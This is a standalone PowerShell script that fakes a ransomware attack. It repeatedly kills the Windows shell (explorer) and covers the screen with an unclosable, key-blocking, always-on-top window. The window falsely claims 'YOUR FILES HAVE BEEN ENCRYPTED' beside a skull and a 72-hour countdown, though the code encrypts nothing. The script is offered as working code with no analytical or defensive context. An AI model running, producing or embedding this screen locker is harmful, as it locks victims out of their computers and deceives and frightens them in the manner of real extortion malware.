Add-Type -AssemblyName System.Windows.Forms,System.Drawing
Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue
$kt=New-Object System.Windows.Forms.Timer
$kt.Interval=1000
$kt.Add_Tick({Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue})
$kt.Start()
$f=New-Object System.Windows.Forms.Form
$f.FormBorderStyle='None';$f.WindowState='Maximized';$f.TopMost=$true;$f.ShowInTaskbar=$false
$f.BackColor='Black';$f.KeyPreview=$true;$f.Cursor=[System.Windows.Forms.Cursors]::No
$f.Add_FormClosing({$_.Cancel=$true});$f.Add_KeyDown({$_.SuppressKeyPress=$true})
$h=New-Object System.Windows.Forms.Label
$h.Dock='Top';$h.Height=100;$h.TextAlign='MiddleCenter';$h.ForeColor='Red';$h.BackColor='Black'
$h.Font=New-Object System.Drawing.Font('Consolas',32,[System.Drawing.FontStyle]::Bold)
$h.Text='    YOUR FILES HAVE BEEN ENCRYPTED    '
$art=@(
'                 uuuuuuu',
'             uu$$$$$$$$$$$uu',
'          uu$$$$$$$$$$$$$$$$$uu',
'         u$$$$$$$$$$$$$$$$$$$$$u',
'        u$$$$$$$$$$$$$$$$$$$$$$$u',
'       u$$$$$$$$$$$$$$$$$$$$$$$$$u',
'       u$$$$$$$$$$$$$$$$$$$$$$$$$u',
'       u$$$$$$"   "$$$"   "$$$$$$u',
'       "$$$$"      u$u       $$$$"',
'        $$$u       u$u       u$$$',
'        $$$u      u$$$u      u$$$',
'         "$$$$uu$$$   $$$uu$$$$"',
'          "$$$$$$$"   "$$$$$$$"',
'            u$$$$$$$u$$$$$$$u',
'             u$"$"$"$"$"$"$u',
'  uuu        $$u$ $ $ $ $u$$       uuu',
' u$$$$        $$$$$u$u$u$$$       u$$$$',
'  $$$$$uu      "$$$$$$$$$"     uu$$$$$$',
'u$$$$$$$$$$$uu    """""    uuuu$$$$$$$$$$',
'$$$$"""$$$$$$$$$$uuu   uu$$$$$$$$$"""$$$"',
' """      ""$$$$$$$$$$$uu ""$"""',
'           uuuu ""$$$$$$$$$$uuu',
'  u$$$uuu$$$$$$$$$uu ""$$$$$$$$$$$uuu$$$',
'  $$$$$$$$$$""""           ""$$$$$$$$$$$"',
'   "$$$$$"                      ""$$$$""',
'     $$$"                         $$$$"'
)
$c=New-Object System.Windows.Forms.Label
$c.Dock='Fill';$c.TextAlign='MiddleCenter';$c.ForeColor='Lime';$c.BackColor='Black'
$c.Font=New-Object System.Drawing.Font('Consolas',12)
$c.Text=$art -join "`n"
$b=New-Object System.Windows.Forms.Label
$b.Dock='Bottom';$b.Height=60;$b.TextAlign='MiddleCenter';$b.ForeColor='Yellow';$b.BackColor='Black'
$b.Font=New-Object System.Drawing.Font('Consolas',16,[System.Drawing.FontStyle]::Bold)
$b.Text='  72:00:00  REMAINING  '
$f.Controls.Add($b);$f.Controls.Add($c);$f.Controls.Add($h)
$end=(Get-Date).AddHours(72)
$tm=New-Object System.Windows.Forms.Timer
$tm.Interval=1000
$tm.Add_Tick({$r=$end-(Get-Date);$b.Text='  '+[math]::Max(0,$r.TotalHours).ToString('00')+':'+$r.Minutes.ToString('00')+':'+$r.Seconds.ToString('00')+'  REMAINING  '})
$tm.Start()
$f.Add_Shown({[System.Media.SystemSounds]::Exclamation.Play()})
[System.Windows.Forms.Application]::Run($f)
